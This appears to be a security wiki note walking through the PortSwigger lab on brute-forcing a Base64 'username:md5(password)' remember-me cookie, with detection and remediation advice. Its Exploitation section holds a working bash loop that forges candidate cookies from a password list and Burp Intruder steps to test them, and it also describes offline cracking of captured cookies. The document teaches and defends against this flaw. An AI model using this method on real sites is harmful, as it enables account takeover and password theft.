# Brute-forcing a Stay-Logged-In Cookie

The "remember me" cookie is not a session reference — it is the credential itself, Base64-encoded. Anyone holding one can brute-force the password offline, with no requests to the server at all.

> [!warning] Authorised use only
> The offline stage of this attack recovers a real password from a real credential. Even performed entirely on your own machine it is credential cracking, and the result is a working login for someone else's account. Use accounts you created, and treat any hash or password recovered during an engagement as client-confidential material requiring disclosure and rotation.

---

## Overview

A well-designed persistent-login cookie is an opaque, random, server-side-stored token — a *reference* the server resolves. This one is a *container*:

```text
stay-logged-in = Base64( username : md5(password) )
```

Three separate mistakes are stacked in that one line, and each is a finding on its own:

| Mistake | Consequence | CWE |
| --- | --- | --- |
| The credential travels in the cookie | The password is present on the client, in logs, in caches | [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| Unsalted MD5 | Fast, parallelisable, rainbow-table-friendly | [CWE-916](https://cwe.mitre.org/data/definitions/916.html) |
| No signature or MAC | The value can be forged, not merely replayed | [CWE-565](https://cwe.mitre.org/data/definitions/565.html) |

The third is what makes this an *unauthenticated* attack. Because nothing signs the cookie, an attacker never needs to steal one — they can construct `carlos:<md5(guess)>` for every candidate password and let the server confirm which is right. The cookie is a password-guessing oracle with none of the login form's protections in front of it.

This is `WSTG-ATHN-05`, *Testing for Vulnerable Remember Password* — see [[Testing-for-Vulnerable-Remember-Password]] for the control on its own terms.

---

## How It Works

### Base64 is not encryption

```bash
# The cookie a real login issues for wiener:peter
printf 'wiener:%s' "$(printf 'peter' | md5sum | cut -d' ' -f1)" | base64 -w0
# d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw

# Decoding is symmetric and needs no key
echo 'd2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw' | base64 -d
# wiener:51dc30ddc473d43a6011e9ebba6ca770
```

Encoding is a transport convenience. It provides no confidentiality and no integrity, and treating it as either is the root design error.

### Two attacks, not one

**Offline, if you have captured a cookie.** Extract the hash and crack it locally at whatever rate your hardware allows — unsalted MD5 runs at billions of guesses per second on a GPU, and common passwords fall to a rainbow table instantly. No requests reach the server, so no rate limit, lockout, CAPTCHA or monitoring applies.

**Online, without any cookie at all.** This is the lab's method and the more general one. Forge the cookie for the target username and every candidate password, then ask the server which one authenticates. It is still password brute force, but aimed at a cookie-validation path that almost never carries the login form's protections.

### Why the protections are missing

Rate limiting, lockout and CAPTCHA get built into the login *handler*. Cookie validation happens in middleware on every request, is considered a read-only identity check, and is written by someone thinking about performance rather than about credential guessing. The result is a second front door with none of the locks.

---

## Finding It

**1. Decode every long-lived cookie.** Anything surviving browser restart, and anything Base64-shaped, gets decoded before you do anything else.

```bash
for c in $(cat cookies.txt); do printf '%s -> ' "$c"; echo "$c" | base64 -d 2>/dev/null; echo; done
```

**2. Look for structure.** A delimiter, a recognisable username, a fixed-length hex field. `username:hash` is the obvious shape; `id|timestamp|hash` and JSON blobs are equally common.

**3. Identify the hash by length.** 32 hex characters is MD5, 40 is SHA-1, 64 is SHA-256. A 60-character string starting `$2y$` is bcrypt, which means the design is far better than this lab's.

**4. Test whether it is signed.** Change one character of the username and send it. If the server rejects with a signature error, there is a MAC. If it simply says "no such user", there is not — and the value is forgeable.

**5. Confirm the derivation.** Hash your own known password and compare against your own cookie. Matching confirms the scheme and lets you forge for any username.

**6. Check what the cookie authorises.** Does it grant a full session, or a limited one requiring re-authentication for sensitive actions? A remember-me token that permits password changes is materially worse than one that only permits browsing.

---

## Exploitation

### Lab walkthrough — PortSwigger `brute-forcing-a-stay-logged-in-cookie`

**Credentials:** `wiener:peter` — **Goal:** log in as `carlos`.

1. Log in as `wiener` with **Stay logged in** ticked, and capture the cookie:

   ```text
   stay-logged-in=d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
   ```

2. Base64-decode it to confirm the format:

   ```text
   wiener:51dc30ddc473d43a6011e9ebba6ca770
   ```

   That hex value is `md5("peter")` — your own password, hashed and handed to you.

3. Generate a candidate cookie for every password in the list:

   ```bash
   while read -r pw; do
     printf 'carlos:%s' "$(printf '%s' "$pw" | md5sum | cut -d' ' -f1)" | base64 -w0
     echo
   done < passwords.txt > cookies.txt
   ```

   For example, `password` yields `Y2FybG9zOjVmNGRjYzNiNWFhNzY1ZDYxZDgzMjdkZWI4ODJjZjk5`.

4. Send a `GET /my-account` request to Intruder, place the payload position on the `stay-logged-in` cookie value, and load `cookies.txt` as a **Simple list**.

   ![unnamed_45f53651ed15418e963a55ebb1b971a6](unnamed_45f53651ed15418e963a55ebb1b971a6.png)

5. Run the attack. Failures redirect to `/login`; the success returns `200` with Carlos's account page. Sorting by status code or length isolates it immediately.
6. Set that cookie in the browser and load `/my-account` to solve the lab.

Lab: <https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie>

> [!note]
> Burp's **Payload processing** can do the hashing and encoding inline — add an *MD5 hash* rule then a *Base64-encode* rule with the prefix `carlos:`. Generating the list up front, as above, makes the mechanism clearer the first time and is easier to debug when something does not match.

---

## Impact

- **Account takeover without touching the login form**, and therefore without triggering anything watching it.
- **Offline cracking of any captured cookie**, at unlimited rate. A cookie recovered from a proxy log, an XSS payload, a shared machine or a backup is a password, not merely a session.
- **Forgery, not just replay.** With no MAC, an attacker can mint candidate cookies for arbitrary usernames — the reason this works with no stolen cookie at all.
- **Credential exposure beyond the application.** The recovered value is the user's actual password, likely reused elsewhere.
- **Long-lived exposure.** Persistent cookies are, by design, valid for weeks or months, so a leaked one stays useful far longer than a session token.

---

## Detection

The forged-cookie attack is unusually detectable, because every failed guess is a request carrying a cookie that has *never been issued by you*.

- **Cookie values you did not mint — the decisive rule.** If persistent tokens were opaque server-side references, an unrecognised value would be an immediate, unambiguous signal. This design forfeits that: because the cookie is derived rather than issued, the server cannot distinguish a forgery from a legitimate value it never recorded. Restoring server-side token storage is therefore both the fix and the detection.
- **Failed cookie-authentication rate per source.** Instrument the middleware, not only the login handler. A source producing hundreds of invalid persistent-cookie presentations is brute-forcing; a real user produces at most one, from an expired token.
- **Many distinct cookie values, one username.** Decode the username portion at the edge and count distinct values per username per source. Legitimate clients present exactly one, repeatedly. A hundred variants of `carlos:` in a minute has no benign explanation.
- **Cookie authentication without a preceding login.** A genuine persistent cookie was issued by a login this system recorded. A stream of presentations from a source that never authenticated is forgery.
- **Successful authentication from an unexpected context.** Once the correct value is found, the attacker holds a working credential and blends in — geolocation, device fingerprint and impossible-travel checks are what remain.

> [!note]
> **The blind spot.** The offline half of this attack is undetectable by construction — no request reaches you while a captured cookie is cracked. The first thing you will see is a successful authentication. That asymmetry is the argument for the storage fix below rather than for better monitoring.

---

## Remediation

### 1. Never put a credential in a cookie — the fix that removes the class

Issue a long, random, unguessable token from a CSPRNG, store its hash server-side alongside the user and an expiry, and resolve it on each request. The cookie then contains no secret derivable back to a password, and an unrecognised value is immediately detectable as forged.

```text
token       = 32 bytes from a CSPRNG, Base64URL-encoded
stored      = SHA-256(token), user_id, expires_at, device_label
cookie      = HttpOnly; Secure; SameSite=Lax; Max-Age=<bounded>
```

### 2. Rotate on use, and detect reuse

Issue a fresh token each time one is redeemed and invalidate the old one. A redeemed-twice token means the value was stolen — treat it as compromise and invalidate the whole family.

### 3. Bound the privilege the token grants

A remember-me token restores a *browsing* session. Password change, email change, payment details and MFA settings require full re-authentication.

### 4. If you must derive, sign it

Where a self-contained token is unavoidable, MAC it with a server-held key and verify before use — so values cannot be forged, only replayed. This is strictly worse than (1) and should be a migration step, not a destination.

### 5. Fix the hashing regardless

Unsalted MD5 is inadequate for password storage independent of this cookie. Argon2id, scrypt or bcrypt, salted per user — see [[Offline-Password-Cracking]] for what a fast-hash store yields once exfiltrated.

### 6. Apply the login protections to the cookie path

Rate-limit failed persistent-token authentication per source and per account, exactly as you do failed logins. This is the second front door, and it needs the same lock.

---

## References

- [PortSwigger Web Security Academy — Brute-forcing a stay-logged-in cookie](https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie)
- [OWASP WSTG — 4.4.5 Testing for Vulnerable Remember Password (WSTG-ATHN-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/05-Testing_for_Vulnerable_Remember_Password)
- [OWASP Cheat Sheet — Session Management: remember-me tokens](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP Cheat Sheet — Password Storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)
- [CWE-522 — Insufficiently Protected Credentials](https://cwe.mitre.org/data/definitions/522.html)
- [CWE-565 — Reliance on Cookies without Validation and Integrity Checking](https://cwe.mitre.org/data/definitions/565.html)
- [CWE-916 — Use of Password Hash With Insufficient Computational Effort](https://cwe.mitre.org/data/definitions/916.html)

---

## Related

- [[Testing-for-Vulnerable-Remember-Password]] — the WSTG control this lab defeats.
- [[Offline-Password-Cracking]] — what the extracted hash is worth once you have it.
- [[Brute-Force-Protection-Rate-Limiting]] — the protections the cookie path is missing.
- [[Broken-Brute-Force-Protection-IP-Block]] — the same absence of limits, reached differently.
- [[Session-Management/Session-Management|Session Management]] — how a persistent token should relate to a session.
- [[Cookies]] — cookie attributes and what client storage can be trusted with.
- [[Intruder]] — payload processing rules for hashing and encoding inline.
- [[Authentication-Testing]] — the module model.
